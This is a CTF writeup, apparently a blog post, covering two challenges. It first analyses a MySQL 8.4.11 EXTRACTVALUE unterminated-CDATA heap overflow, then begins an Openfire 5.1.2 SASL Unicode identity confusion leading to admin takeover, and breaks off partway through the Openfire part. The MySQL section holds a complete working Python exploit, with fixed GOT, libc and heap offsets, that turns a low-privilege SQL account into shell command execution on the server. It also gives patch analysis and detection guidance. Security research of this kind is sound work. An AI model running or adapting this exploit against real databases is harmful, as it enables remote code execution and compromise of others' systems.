---
title: "QWB 2026 mysql-shop && happycms Writeup"
slug: "qwb-2026-writeup"
date: 2026-11-28T12:00:00+08:00
description: "Lab notes on a MySQL CDATA heap overwrite and Openfire SASL Unicode identity confusion."
categories: ["CTF"]
tags: ["QWB", "MySQL", "Openfire"]
tocOpen: true
---

## mysql-shop



### 0. Submission Information

- Researcher and contact: Not provided. `Laboris` is the challenge's required homepage text, not verified researcher attribution.
- Vendor and product: Oracle MySQL Server; the tested build is the x86-64 `mysqld` in the official `mysql:8.4.11` container.
- Class: XML CDATA length underflow leading to a heap out-of-bounds write and, in the tested deployment, remote command execution. CWE-190 and CWE-787 describe the mechanism, not a vendor severity rating.
- Investigation and validation date: 2026-11-28; original discovery date unknown.
- CVE mapping: Unconfirmed. ZDI case ID: Unknown.

### 1. Vulnerability Title

Oracle MySQL Server 8.4.11 `EXTRACTVALUE` unterminated-CDATA heap overwrite enabling command execution from a low-privilege SQL account.

### 2. High-level Overview

Mallory has only the challenge-supplied `player` account with `SELECT` on `sample_store.*`. She passes unterminated CDATA to `EXTRACTVALUE`, causing an XML text node to carry an invalid enormous length. Subsequent node rendering overwrites an adjacent heap object. A long user-variable name containing NUL positions that object; the exploit leaks a libc pointer, overwrites writable `strlen@GOT`, and passes a shell command as a SELECT column name to `system`. On the authorized VM, the database container executed the command and the HTTP homepage became `pwned by Laboris`.

This chain **requires an existing low-privilege `player` credential**. It does not demonstrate anonymous, account-free exploitation. It needs no database administrator privilege or victim interaction. The exploit uses MySQL over TCP/3306; HTTP/80 is used only to verify the outcome. The tested topology is a Debian 13.8 VM with MySQL 8.4.11 and Nginx containers sharing a site volume, where the database user can write `/srv/www/index.html`. This specific RCE chain also depends on the tested non-PIE binary, writable GOT, observed libc `strlen` IFUNC offset, SELECT metadata path, and SQL backslash escaping. Their prevalence in other installations is unknown.

Available 8.4.0–8.4.11 release tags retain the invalid-length branch; inspected 8.4.13 and 8.4.13.1 source tags contain the fix. No public 8.4.12 tag was available to inspect, so it is not represented as an individually verified snapshot. The history shows that the [2006 Bug#18285 change](https://github.com/mysql/mysql-server/commit/9bf1fb4c198f6a80dbee8d0ff3e2f279a415ba89) introduced CDATA scanning and subtraction of the nine-byte opening and three-byte closing markers without rejecting a missing terminator; the [2026 Bug#39905057 change](https://github.com/mysql/mysql-server/commit/295b58e4d3be9cac3c9f8cf953255a7f89682e6e) added an unterminated-CDATA error path and is included in the 8.4.13 tag. 8.4.0 is the **earliest affected 8.4 release source inspected**, not a claim about the first affected MySQL release overall; intervening historical releases since 2006 were not individually inspected.

### 3. Root Cause Analysis

#### Entry point and invalid XML length

We start with `SELECT EXTRACTVALUE(...)` sent by `player`. `Item_func_xml_extractvalue::val_str` obtains the XML argument, calls the parser, then renders the XPath node set. Its error path would turn a parse failure into SQL NULL, but this input does not take that path.

**MySQL 8.4.11, `sql/item_xmlfunc.cc:2481-2497`**

```c++
String *Item_func_xml_extractvalue::val_str(String *str) {
  String *res;
  null_value = false;
  if (!nodeset_func && parse_xpath(args[1])) {
    assert(is_nullable());
    null_value = true;
    return nullptr;
  }

  tmp_value.set("", 0, collation.collation);
  if (!nodeset_func || !(res = args[0]->val_str(str)) ||
      !parse_xml(res, &pxml) || !(res = nodeset_func->val_str(&tmp_value))) {
    null_value = true;
    return nullptr;
  }
  return res;
}
```

The wrapper registers `xml_value` as a callback and passes the whole input to `my_xml_parse`. A successful parser return allows node rendering to continue.

**MySQL 8.4.11, `sql/item_xmlfunc.cc:2444-2479`**

```c++
static bool parse_xml(String *raw_xml, ParsedXML *parsed_xml_buf) {
  MY_XML_PARSER p;
  MY_XML_USER_DATA user_data;
  int rc;

  parsed_xml_buf->clear();

  /* Prepare XML parser */
  my_xml_parser_create(&p);
  p.flags = MY_XML_FLAG_RELATIVE_NAMES | MY_XML_FLAG_SKIP_TEXT_NORMALIZATION;
  user_data.level = 0;
  user_data.pxml = parsed_xml_buf;
  user_data.parent = 0;
  my_xml_set_enter_handler(&p, xml_enter);
  my_xml_set_value_handler(&p, xml_value);
  my_xml_set_leave_handler(&p, xml_leave);
  my_xml_set_user_data(&p, &user_data);

  /* Add root node */
  p.current_node_type = MY_XML_NODE_TAG;
  xml_enter(&p, raw_xml->ptr(), 0);

  /* Execute XML parser */
  if ((rc = my_xml_parse(&p, raw_xml->ptr(), raw_xml->length())) != MY_XML_OK) {
    char buf[128];
    snprintf(buf, sizeof(buf) - 1, "parse error at line %d pos %lu: %s",
             my_xml_error_lineno(&p) + 1,
             static_cast<ulong>(my_xml_error_pos(&p)) + 1,
             my_xml_error_string(&p));
    push_warning_printf(current_thd, Sql_condition::SL_WARNING, ER_WRONG_VALUE,
                        ER_THD(current_thd, ER_WRONG_VALUE), "XML", buf);
  }
  my_xml_parser_free(&p);

  return rc == MY_XML_OK;
}
```

The scanner initially sets both `a.beg` and `a.end` to the CDATA opener. The PoC suffix contains no `]]>`; the loop therefore never updates `a.end`, yet still labels the token `MY_XML_CDATA`.

**MySQL 8.4.11, `strings/xml.cc:164-185`**

```c++
  a->beg = p->cur;
  a->end = p->cur;

  if (!my_xml_parser_prefix_cmp(p, STRING_WITH_LEN("<!--"))) {
    for (; p->cur < p->end; p->cur++) {
      if (!my_xml_parser_prefix_cmp(p, STRING_WITH_LEN("-->"))) {
        p->cur += 3;
        break;
      }
    }
    a->end = p->cur;
    lex = MY_XML_COMMENT;
  } else if (!my_xml_parser_prefix_cmp(p, STRING_WITH_LEN("<![CDATA["))) {
    p->cur += 9;
    for (; p->cur < p->end - 2; p->cur++) {
      if (p->cur[0] == ']' && p->cur[1] == ']' && p->cur[2] == '>') {
        p->cur += 3;
        a->end = p->cur;
        break;
      }
    }
    lex = MY_XML_CDATA;
```

The parser unconditionally advances `a.beg` by nine and retreats `a.end` by three. Their actual difference is `-12`, which becomes `2^64 - 12` when converted to a 64-bit `size_t`. There is no unterminated-CDATA rejection before the callback.

**MySQL 8.4.11, `strings/xml.cc:335-350`**

```c++
  while (p->cur < p->end) {
    MY_XML_ATTR a;
    if (p->cur[0] == '<') {
      int lex;
      int question = 0;
      int exclam = 0;

      lex = my_xml_scan(p, &a);

      if (MY_XML_COMMENT == lex) continue;

      if (lex == MY_XML_CDATA) {
        a.beg += 9;
        a.end -= 3;
        my_xml_value(p, a.beg, (size_t)(a.end - a.beg));
        continue;
```

`my_xml_value` only invokes the registered callback. The callback stores the bad length as node `beg/end` pointers; it does not copy bytes yet.

**MySQL 8.4.11, `strings/xml.cc:221-223`**

```c++
static int my_xml_value(MY_XML_PARSER *st, const char *str, size_t len) {
  return (st->value) ? (st->value)(st, str, len) : MY_XML_OK;
}
```

**MySQL 8.4.11, `sql/item_xmlfunc.cc:2396-2407`**

```c++
int xml_value(MY_XML_PARSER *st, const char *attr, size_t len) {
  auto *data = reinterpret_cast<MY_XML_USER_DATA *>(st->user_data);
  MY_XML_NODE node;

  node.parent = data->parent;  // Set parent for the new text node to old parent
  node.level = data->level;
  node.type = MY_XML_NODE_TEXT;
  node.beg = attr;
  node.end = attr + len;
  data->pxml->push_back(node);
  return MY_XML_OK;
}
```

XPath rendering later passes that text-node length to `String::append`. The target character set takes the ASCII-compatible branch: `m_length + arg_length` wraps while `memcpy` still receives the enormous length. A local debugger recorded `18446744073709551604` at this call and showed corruption of the adjacent heap object.

**MySQL 8.4.11, `sql/item_xmlfunc.cc:162-184`**

```c++
  String *val_str(String *str) override {
    XPathFilter res;
    val_nodeset(&res);
    ActiveNodes active(pxml.size(), false);
    for (auto &flt : res) {
      for (uint j = 0; j < pxml.size(); j++) {
        const MY_XML_NODE *node = &pxml[j];
        if (node->type == MY_XML_NODE_TEXT && node->parent == flt.num)
          active[j] = true;
      }
    }

    str->length(0);
    str->set_charset(collation.collation);
    for (uint i = 0; i < pxml.size(); i++) {
      if (active[i]) {
        const MY_XML_NODE *node = &pxml[i];
        if (str->length()) str->append(" ", 1, &my_charset_latin1);
        str->append(node->beg, node->end - node->beg);
      }
    }
    return str;
  }
```

**MySQL 8.4.11, `sql-common/sql_string.cc:435-457`**

```c++
bool String::append(const char *s, size_t arg_length) {
  if (!arg_length) return false;

  /*
    For an ASCII incompatible string, e.g. UCS-2, we need to convert
  */
  if (m_charset->mbminlen > 1) {
    const size_t add_length = arg_length * m_charset->mbmaxlen;
    uint dummy_errors;
    if (mem_realloc(m_length + add_length)) return true;
    m_length += copy_and_convert(m_ptr + m_length, add_length, m_charset, s,
                                 arg_length, &my_charset_latin1, &dummy_errors);
    return false;
  }

  /*
    For an ASCII compatible string we can just append.
  */
  if (mem_realloc_exp(m_length + arg_length)) return true;
  memcpy(m_ptr + m_length, s, arg_length);
  m_length += arg_length;
  return false;
}
```

#### Controlled object, leak, and write

The PoC positions a persistent object with a quoted user-variable name containing `\0`. The grammar accepts a text token after `@`; the lexer decodes `\0` to NUL under the target SQL mode. The target's queried `@@sql_mode` does not contain `NO_BACKSLASH_ESCAPES`.

**MySQL 8.4.11, `sql/sql_yacc.yy:11456-11470`**

```c++
in_expression_user_variable_assignment:
          '@' ident_or_text SET_VAR expr
          {
            push_warning(YYTHD, Sql_condition::SL_WARNING,
                         ER_WARN_DEPRECATED_SYNTAX,
                         ER_THD(YYTHD, ER_WARN_DEPRECATED_USER_SET_EXPR));
            $$ = NEW_PTN PTI_variable_aux_set_var(@$, $2, $4);
          }
        ;

rvalue_system_or_user_variable:
          '@' ident_or_text
          {
            $$ = NEW_PTN PTI_user_variable(@$, $2);
          }
```

**MySQL 8.4.11, `sql/sql_lex.cc:1086-1103`**

```c++
          if (!(lip->m_thd->variables.sql_mode & MODE_NO_BACKSLASH_ESCAPES) &&
              *str == '\\' && str + 1 != end) {
            switch (*++str) {
              case 'n':
                *to++ = '\n';
                break;
              case 't':
                *to++ = '\t';
                break;
              case 'r':
                *to++ = '\r';
                break;
              case 'b':
                *to++ = '\b';
                break;
              case '0':
                *to++ = 0;  // Ascii null
                break;
```

The name check stops at NUL, whereas allocation uses `name.length()`. The prefix passes the length check while the suffix still controls the `user_var_entry` allocation size. This is a layout aid, not the out-of-bounds write itself.

**MySQL 8.4.11, `sql/table.cc:3783-3812`**

```c++
bool check_column_name(const Name_string &namestring) {
  size_t valid_length = 0;
  bool length_error = false;
  if (validate_string(system_charset_info, namestring.ptr(),
                      namestring.length(), &valid_length, &length_error)) {
    return true;
  }
  const char *name = namestring.ptr();
  // name length in symbols
  size_t name_length = 0;
  bool last_char_is_space = true;
  const char *name_end = name + namestring.length();
  const bool is_multibyte = use_mb(system_charset_info);

  while (*name) {
    last_char_is_space = my_isspace(system_charset_info, *name);
    if (is_multibyte) {
      const int len = my_ismbchar(system_charset_info, name, name_end);
      if (len) {
        name += len;
        name_length++;
        continue;
      }
    }
    name++;
    name_length++;
  }
  /* Error if empty or too long column name */
  return last_char_is_space || (name_length > NAME_CHAR_LEN);
}
```

**MySQL 8.4.11, `sql/item_func.cc:6079-6094`**

```c++
user_var_entry *user_var_entry::create(THD *thd, const Name_string &name,
                                       const CHARSET_INFO *cs) {
  if (check_column_name(name)) {
    my_error(ER_ILLEGAL_USER_VAR, MYF(0), name.ptr());
    return nullptr;
  }

  user_var_entry *entry;
  const size_t size =
      ALIGN_SIZE(sizeof(user_var_entry)) + (name.length() + 1) + extra_size;
  if (!(entry = (user_var_entry *)my_malloc(key_memory_user_var_entry, size,
                                            MYF(MY_WME | ME_FATALERROR))))
    return nullptr;
  entry->init(thd, name, cs);
  return entry;
}
```

The object contains `m_ptr`, `m_length`, `m_type`, and `m_owner` in order. The PoC points `m_ptr` at writable `strlen@GOT`, sets the length to 16, and points `m_owner` at usable zero-initialized lock storage in the target image. `SELECT HEX(@victim)` then reads the libc pointer from the GOT; this leak was observed on the VM.

**MySQL 8.4.11, `sql/item_func.h:3110-3136`**

```c++
  static const size_t extra_size = sizeof(double);
  char *m_ptr;         ///< Value
  size_t m_length;     ///< Value length
  Item_result m_type;  ///< Value type
  THD *m_owner;
  /**
    Set to the id of the most recent query that has used the variable.
    Used in binlogging: When set, there is no need to add a reference to this
    variable to the binlog. Imagine it is this:

        INSERT INTO t SELECT @a:=10, @a:=@a+1.

    Then we have a Item_func_get_user_var (because of the `@a+1`) so we
    think we have to write the value of `@a` to the binlog. But before that,
    we have a Item_func_set_user_var to create `@a` (`@a:=10`), in this we mark
    the variable as "already logged" so that it won't be logged
    by Item_func_get_user_var (because that's not necessary).
  */
  query_id_t m_used_query_id;

 public:
  user_var_entry() = default; /* Remove gcc warning */

  THD *owner_session() const { return m_owner; }

  Simple_cstring entry_name;  // Variable name
  DTCollation collation;      // Collation with attributes
```

The write assigns a 15-byte string. `store` calls `mem_realloc` with length 16, matching the forged `m_length`, so it skips `my_realloc` and writes directly to `m_ptr`. The first eight bytes are the calculated `system` address; the next seven preserve the adjacent GOT pointer, and the terminating NUL replaces its already-zero high byte.

**MySQL 8.4.11, `sql/item_func.cc:6096-6112`**

```c++
bool user_var_entry::mem_realloc(size_t length) {
  if (length <= extra_size) {
    /* Enough space to store value in value struct */
    free_value();
    m_ptr = internal_buffer_ptr();
  } else {
    /* Allocate an external buffer */
    if (m_length != length) {
      if (m_ptr == internal_buffer_ptr()) m_ptr = nullptr;
      if (!(m_ptr = (char *)my_realloc(
                key_memory_user_var_entry_value, m_ptr, length,
                MYF(MY_ALLOW_ZERO_PTR | MY_WME | ME_FATALERROR))))
        return true;
    }
  }
  return false;
}
```

**MySQL 8.4.11, `sql/item_func.cc:6126-6149`**

```c++
bool user_var_entry::store(const void *from, size_t length, Item_result type) {
  assert_locked();

  // Store strings with end \0
  if (mem_realloc(length + (type == STRING_RESULT))) return true;
  if (type == STRING_RESULT) m_ptr[length] = 0;  // Store end \0

  // Avoid memcpy of a my_decimal object, use copy CTOR instead.
  if (type == DECIMAL_RESULT) {
    assert(length == sizeof(my_decimal));
    const my_decimal *dec = static_cast<const my_decimal *>(from);
    dec->sanity_check();
    new (m_ptr) my_decimal(*dec);
  } else if (length > 0) {
    memcpy(m_ptr, from, length);
  }

  m_length = length;
  m_type = type;

  set_used_query_id(current_thd->query_id);

  return false;
}
```

#### Command trigger and fix

The protocol calls `strlen` on a SELECT column name while sending metadata. The PoC uses a shell command as a SELECT literal, which this build exposes as `field->col_name`; local GDB tracing confirmed that argument. Once the GOT slot points to `system`, the call executes `printf 'pwned by Laboris' > /srv/www/index.html`. The target's HTTP response confirms that the file contents changed.

**MySQL 8.4.11, `sql/protocol_classic.cc:3179-3189`**

```c++
  if (has_client_capability(CLIENT_PROTOCOL_41)) {
    if (store_string(STRING_WITH_LEN("def"), cs) ||
        store_string(field->db_name, strlen(field->db_name), cs) ||
        store_string(field->table_name, strlen(field->table_name), cs) ||
        store_string(field->org_table_name, strlen(field->org_table_name),
                     cs) ||
        store_string(field->col_name, strlen(field->col_name), cs) ||
        store_string(field->org_col_name, strlen(field->org_col_name), cs) ||
        packet->mem_realloc(packet->length() + 12)) {
      send_metadata = false;
      return true;
```

The MySQL 8.4.13 source adds a separate unterminated-CDATA token and returns an XML error before the subtraction. These excerpts are from the inspected release tag; the same PoC was not run against 8.4.13.

**MySQL 8.4.13, `strings/xml.cc:179-193`**

```c++
  } else if (!my_xml_parser_prefix_cmp(p, STRING_WITH_LEN("<![CDATA["))) {
    p->cur += 9;
    for (; p->cur < p->end - 2; p->cur++) {
      if (p->cur[0] == ']' && p->cur[1] == ']' && p->cur[2] == '>') {
        p->cur += 3;
        a->end = p->cur;
        break;
      }
    }
    if (a->end == a->beg) {
      p->cur = p->end;
      a->end = p->cur;
      lex = MY_XML_CDATA_UNTERMINATED;
    } else
      lex = MY_XML_CDATA;
```

**MySQL 8.4.13, `strings/xml.cc:352-363`**

```c++
      if (MY_XML_COMMENT == lex) continue;

      if (lex == MY_XML_CDATA_UNTERMINATED) {
        sprintf(p->errstr, "unexpected END-OF-INPUT");
        return MY_XML_ERROR;
      }

      if (lex == MY_XML_CDATA) {
        a.beg += 9;
        a.end -= 3;
        my_xml_value(p, a.beg, (size_t)(a.end - a.beg));
        continue;
```

A fix should require a real closing delimiter, ensure `end >= beg`, and return an error before converting any pointer difference to an unsigned length. Regression coverage should include missing and present terminators, long prefixes, and the low-privilege SELECT path.

### 4. Proof-of-Concept (PoC)

The test environment was the official MySQL 8.4.11 container with Oracle Linux 9 userland inside an x86-64 Debian 13.8 VM; the attacker client used Python 3.14.6 and PyMySQL 1.4.6. Actual `SHOW GRANTS` output gave `USAGE ON *.*` and `SELECT ON sample_store.*`; `@@secure_file_priv` was `NULL`, and `@@sql_mode` did not contain `NO_BACKSLASH_ESCAPES`. Ordinary SQL file export was therefore not the homepage-write route.

The PoC file is `poc/exploit_mysql_shop.py`, SHA-256 `d8edd4e9e95650753d316032d0f96afb0db691e46f95bf299215b59f7cf2ac0f`. When run from this report package, provide the supplied `player` password using `--password` or `MYSQL_SHOP_PASSWORD`; no credential is stored in the report. With PyMySQL available, run from this report directory:

```bash
python3 poc/exploit_mysql_shop.py --password "$MYSQL_SHOP_PASSWORD"
```

This is a **MySQL-protocol** finding; no HTTP request triggers the flaw. The raw MySQL wire packets were not preserved. Through PyMySQL `cursor.execute`, the executed script sent COM\_QUERY statements including `SELECT EXTRACTVALUE(%s, '/')`, `SELECT HEX(@victim)`, `SELECT HEX(@victim:=%s)`, and `SELECT %s`. This describes the actual PoC source input; it is **not presented as a captured wire transcript**. The complete source below determines every variable-name, XML-suffix, and assignment byte. The XML parameter is `b"P" * 352 + b"<![CDATA[" + forged_suffix()` with no CDATA terminator; the final SELECT parameter is the shell command that writes the shared homepage.

Local control: eight grooming sessions using closed CDATA and a long comment completed normally; the malformed exploit query on the identical local image leaked libc, a GDB hardware watchpoint recorded the GOT write, and the command-created marker file existed in that isolated container. The first target attempt without grooming missed the heap layout. The eight valid grooming sessions then preceded a successful target chain. Before exploitation the homepage included `<h1>Sample store</h1>`; after the first success an independent `curl` returned `pwned by Laboris`. The standalone delivered program was run again against the target and produced:

```txt
attempt 1: heap grooming
libc=0x7fc03f45b000 system=0x7fc03f4aa520
verified http://192.168.100.123/: pwned by Laboris
```

`python3 -m py_compile` passed. This is actual target output, not a prediction. No 8.4.13 runtime test was performed. The PoC changes the homepage and a missed layout can restart `mysqld`; the challenge snapshot is the appropriate reset mechanism. The successful homepage was left intact as requested.

Complete Python PoC, byte-for-byte identical to the attached file:

```py
#!/usr/bin/env python3
"""MySQL 8.4.11 mysql-shop RCE, using only the supplied player SQL account.

Requires PyMySQL. The default target and password are read from the challenge
bundle; --password or MYSQL_SHOP_PASSWORD can override the latter.
"""

import argparse
import os
from pathlib import Path
import re
import struct
import time
from urllib.request import urlopen

import pymysql


GOT_STRLEN = 0x3C41488
STRLEN_LIBC_OFFSET = 0x16F7E0  # Resolved IFUNC in the supplied VM image/CPU.
SYSTEM_LIBC_OFFSET = 0x4F520
FAKE_OWNER = 0x4124E38  # LOCK_thd_data lands at zero-filled BSS 0x4126000.
PREFIX_LENGTH = 352
PAD_LENGTH = 359
NAME_TAIL = 269
WARMUP_FILLS = (0, 1, 2, 3, 4, 5, 3, 3)
HOME_TEXT = "pwned by Laboris"
HOME_COMMAND = "printf 'pwned by Laboris' > /srv/www/index.html"


def challenge_password() -> str:
    override = os.environ.get("MYSQL_SHOP_PASSWORD")
    if override:
        return override
    challenge = (Path(__file__).resolve().parent.parent / "timu.txt").read_text()
    match = re.search(r"player（密码([^）]+)）", challenge)
    if not match:
        raise ValueError("player password not found in timu.txt")
    return match.group(1)


def connect(args):
    return pymysql.connect(
        host=args.host,
        port=args.port,
        user="player",
        password=args.password,
        database="sample_store",
        connect_timeout=5,
        read_timeout=15,
    )


def variable_name(marker: str, pad: str) -> str:
    # The SQL lexer turns \\0 into NUL. check_column_name stops at NUL, while
    # user_var_entry::create allocates according to the full decoded length.
    return "A\\0" + marker + pad * max(0, NAME_TAIL - len(marker))


def setup_heap(cursor, fill_count: int) -> str:
    for index in range(fill_count):
        name = variable_name(f"f{index:04x}", "C")
        cursor.execute("SELECT @'" + name + "':=1")
        cursor.fetchall()

    cursor.execute(f"SELECT @pad:=REPEAT('A',{PAD_LENGTH})")
    cursor.fetchall()
    victim = variable_name("0000", "B")
    cursor.execute("SELECT @'" + victim + "':=1")
    cursor.fetchall()
    cursor.execute("SELECT @pad:=NULL")
    cursor.fetchall()
    return victim


def warmup(args, fill_count: int):
    # This valid XML has the same 352-byte text allocation and similar input
    # length as the vulnerable query; the trailing comment adds no output.
    xml = b"P" * PREFIX_LENGTH + b"<![CDATA[Q]]><!--" + b"R" * 510 + b"-->"
    with connect(args) as connection:
        with connection.cursor() as cursor:
            victim = setup_heap(cursor, fill_count)
            cursor.execute("SELECT EXTRACTVALUE(%s, '/')", (xml,))
            cursor.fetchall()
            cursor.execute("SELECT @'" + victim + "'")
            cursor.fetchall()


def forged_suffix() -> bytes:
    # The unterminated CDATA length wraps to SIZE_MAX-11. The exact image's
    # AVX512 memcpy writes our first 256 suffix bytes from output+353 onward.
    suffix = bytearray(b"Q" * 512)
    fields = {
        7: 0x195,                    # Adjacent malloc chunk header.
        15: (0x4D2 << 32) | 0x1B,
        23: 0x168,
        31: 0, 39: 0,               # entry_name fields, unused by lookup.
        47: GOT_STRLEN,              # user_var_entry::m_ptr.
        55: 16,                      # m_length includes space for final NUL.
        63: 0,                       # STRING_RESULT.
        71: FAKE_OWNER,              # m_owner for the assignment lock.
        79: 0, 87: 0, 95: 0,
        103: 0x3E7ECC0,              # utf8mb4 collation pointer.
        111: (3 << 32) | 2,
        119: 0,
    }
    for offset, value in fields.items():
        struct.pack_into("<Q", suffix, offset, value)
    return bytes(suffix)


def exploit_once(args):
    xml = b"P" * PREFIX_LENGTH + b"<![CDATA[" + forged_suffix()
    with connect(args) as connection:
        with connection.cursor() as cursor:
            victim = setup_heap(cursor, 3)
            cursor.execute("SELECT EXTRACTVALUE(%s, '/')", (xml,))
            cursor.fetchall()

            cursor.execute("SELECT HEX(@'" + victim + "')")
            observed = cursor.fetchone()[0]
            if not isinstance(observed, str) or len(observed) != 32:
                raise RuntimeError(f"heap layout missed (variable={observed!r})")
            leaked = bytes.fromhex(observed)
            strlen_address = struct.unpack("<Q", leaked[:8])[0]
            libc_base = strlen_address - STRLEN_LIBC_OFFSET
            if libc_base <= 0 or libc_base & 0xFFF or leaked[15] != 0:
                raise RuntimeError(f"unexpected GOT contents: {observed}")
            system_address = libc_base + SYSTEM_LIBC_OFFSET
            print(f"libc={libc_base:#x} system={system_address:#x}", flush=True)

            # user_var_entry::mem_realloc skips realloc when its forged
            # m_length matches new length+1. Preserve the next GOT pointer's
            # low seven bytes; its high byte is already zero.
            overwrite = struct.pack("<Q", system_address) + leaked[8:15]
            cursor.execute("SELECT HEX(@'" + victim + "':=%s)", (overwrite,))
            cursor.fetchall()

            # send_field_metadata calls strlen(field_name). Our chosen literal
            # becomes system(command) after the GOT write.
            cursor.execute("SELECT %s", (HOME_COMMAND,))
            cursor.fetchall()


def homepage_matches(url: str) -> tuple[bool, str]:
    with urlopen(url, timeout=5) as response:
        body = response.read(4096).decode("utf-8", errors="replace")
    return body.strip() == HOME_TEXT, body


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--host", default="192.168.100.123")
    parser.add_argument("--port", type=int, default=3306)
    parser.add_argument("--url", default="http://192.168.100.123/")
    parser.add_argument("--password", default=None)
    parser.add_argument("--attempts", type=int, default=3)
    args = parser.parse_args()
    args.password = args.password or challenge_password()

    for attempt in range(1, args.attempts + 1):
        print(f"attempt {attempt}: heap grooming", flush=True)
        try:
            for fill in WARMUP_FILLS:
                warmup(args, fill)
            exploit_once(args)
            ok, body = homepage_matches(args.url)
            if ok:
                print(f"verified {args.url}: {body.strip()}", flush=True)
                return 0
            print(f"command sent; homepage currently {body[:120]!r}", flush=True)
        except (pymysql.MySQLError, OSError, RuntimeError) as exc:
            print(f"attempt {attempt} failed: {exc}", flush=True)
        if attempt < args.attempts:
            time.sleep(3)  # Allow docker-compose to restart a crashed DB.

    return 1


if __name__ == "__main__":
    raise SystemExit(main())
```

### 5. Software Download Link

- [Official MySQL downloads](https://dev.mysql.com/downloads/mysql/) and the [Docker Official Image page](https://hub.docker.com/_/mysql). The tested `mysql:8.4.11` image came from the supplied VM; current public availability of that older tag was not checked.
- SHA-256 of the extracted `mysqld`: `b7fbad1d47baa9ed9ecaf4574d87a1f3c38ec279867502a3e5c9f9edf4ec3399`. The whole-image digest was not preserved. The inspected [MySQL 8.4.11 source tag](https://github.com/mysql/mysql-server/tree/mysql-8.4.11) is a source reference, not a checksum for the running package.

### 6. Detection Guidance (Optional)

Where SQL audit data is available, look for `EXTRACTVALUE` arguments containing unterminated `<![CDATA[`, repeated creation of long user-variable names with escaped NUL, and rapid reconnects. Heap corruption may coincide with `mysqld` exits; unexpected changes to the shared homepage are an outcome indicator in this topology. These suggestions follow the observed input and effect; audit-product coverage was not tested. Prefer a release with the inspected CDATA rejection branch and restrict untrusted accounts' access to vulnerable XML SQL functions.

### 7. Attachments

- `poc/exploit_mysql_shop.py`: the complete, actually executed network PoC shown above; SHA-256 is in section 4.
- This report contains exact source excerpts, the SQL input construction, and observed target output. The target binary, libc, full GDB logs, and raw MySQL capture are **not attached**; no raw wire capture was saved.

### 8. Disclosure Status

Public MySQL 8.4.13 source contains an unterminated-CDATA fix. Whether this complete RCE chain has been publicly described or assigned a corresponding CVE, and any external disclosure history, are unconfirmed. This work did not send a report to Oracle, ZDI, or another external program. The ZDI submission date and researcher attribution preference are unknown. This private draft is not a submitted report.

## happycms



### 0. Submission Information

| Field | Value |
| --- | --- |
| Researcher / contact | Not provided / not provided |
| Vendor / product | Ignite Realtime / Openfire |
| Tested version | Openfire 5.1.2, `xmppserver-5.1.2.jar`, Manifest Implementation-Version 5.1.2 |
| Vulnerability class | Identity authorization confusion, cross-account password change and plugin code execution; CWE-863 is a relevant classification |
| Discovery date | Unknown; the preserved lab record is dated 2026-11-28 |
| CVE / ZDI case ID | Unknown / unknown |

### 1. Vulnerability Title

Ignite Realtime Openfire 5.1.2 SASL Unicode identity authorization confusion enables administrator account takeover and plugin code execution.

### 2. High-level Overview

Mallory starts without an account or credentials. She registers `admın` (the middle character is U+0131, dotless i) through XMPP in-band registration, authenticates with her chosen password as the SASL PLAIN authentication identity (`authcid`), and requests `admin` as the authorization identity (`authzid`). The default case insensitive policy uses Java `equalsIgnoreCase` and treats these distinct stored usernames as the same identity. The server binds `admin@192.168.247.128/laboris`. Mallory then changes the real administrator password through that XMPP session, logs into the HTTP admin console, and uploads a Java plugin. In the lab, the plugin rewrote the public homepage; an independent unauthenticated GET returned `Hacked by Laboris`. The crossed boundary is between `authcid` and `authzid`. The exploit did not steal a session, break TLS, use a pre-existing account, or use SSH.

The authorized target was an Ubuntu 24.04.3 x86\_64 lab VM at `192.168.247.128`, with XMPP on 5222 and the HTTP console on 9090. The chain needs in-band registration, password changes, `xmpp.auth.ignorecase`, and plugin upload enabled, plus an existing `admin` user. The 5.1.2 JAR defaults support these settings; the end-to-end VM run confirms the effective lab path. Deployment prevalence is unknown. One complete successful run is preserved; it does not establish a general success rate.

I checked the JARs extracted read-only from the VM disk, JADX 1.5.6 reconstructions, the PoC, and the preserved run record. The original raw HTTP plugin upload POST was not retained; Section 4 explicitly records that evidence gap.

### 3. Root Cause Analysis

**Expected boundary.** Because the account store distinguishes the usernames, the password for `admın` should authenticate only `admın`, not authorize `admin`. The assessed Openfire 5.1.2 main JAR is `../../extracted/openfire/lib/xmppserver-5.1.2.jar`, SHA-256 `7242ef85fc86f3bb762c63a5ee4a428634fbe81b47bfda3220891f8354c47e2e`. Its dependency `../../extracted/openfire/lib/libidn-1.35.jar` has SHA-256 `9090d92c93fc270c592680090473aae73e59131db2b6291f62025fc2c158d32d`. The following Java excerpts are JADX 1.5.6 reconstructions of these exact JARs. Their line numbers are generated decompiler locations, not original source locations. The packaged `web.xml` and delivered plugin source are labeled separately. Bytecode checks also confirmed that `DefaultAuthorizationPolicy` invokes `String.equalsIgnoreCase`, `UserManager` invokes `Stringprep.nodeprep`, and `IQRegisterHandler` uses the shown defaults and calls `User.setPassword`.

#### 3.1 Anonymous registration of a distinct account

The registration handler defaults in-band registration and password changes to true unless overridden. A writable user provider is another prerequisite in this lab.

**`../../extracted/openfire/lib/xmppserver-5.1.2.jar` → `org/jivesoftware/openfire/handler/IQRegisterHandler.java`, generated lines 93–96 (JADX 1.5.6, bounded exact excerpt).**

```java
        JiveGlobals.migrateProperty("register.inband");
        JiveGlobals.migrateProperty("register.password");
        registrationEnabled = JiveGlobals.getBooleanProperty("register.inband", true);
        canChangePassword = JiveGlobals.getBooleanProperty("register.password", true);
```

The XMPP `jabber:iq:register` `set` IQ reaches this handler. A missing session is rejected, but an unauthenticated connected session can still enter the `set` branch. These two excerpts are from one large function; its `get` query branch between them is omitted.

**`../../extracted/openfire/lib/xmppserver-5.1.2.jar` → `org/jivesoftware/openfire/handler/IQRegisterHandler.java`, generated lines 100–111 (JADX 1.5.6, bounded exact excerpt).**

```java
    public IQ handleIQ(IQ packet) throws PacketException, UnauthorizedException {
        String username;
        User newUser;
        ClientSession session = this.sessionManager.getSession(packet.getFrom());
        IQ reply = null;
        if (session == null) {
            Log.warn("Error during registration. No session found for '{}'", packet.getFrom());
            IQ reply2 = IQ.createResultIQ(packet);
            reply2.setChildElement(packet.getChildElement().createCopy());
            reply2.setError(PacketError.Condition.internal_server_error);
            return reply2;
        }
```

**`../../extracted/openfire/lib/xmppserver-5.1.2.jar` → `org/jivesoftware/openfire/handler/IQRegisterHandler.java`, generated lines 149–298 (JADX 1.5.6, bounded exact excerpt).**

```java
        } else if (IQ.Type.set.equals(packet.getType())) {
            try {
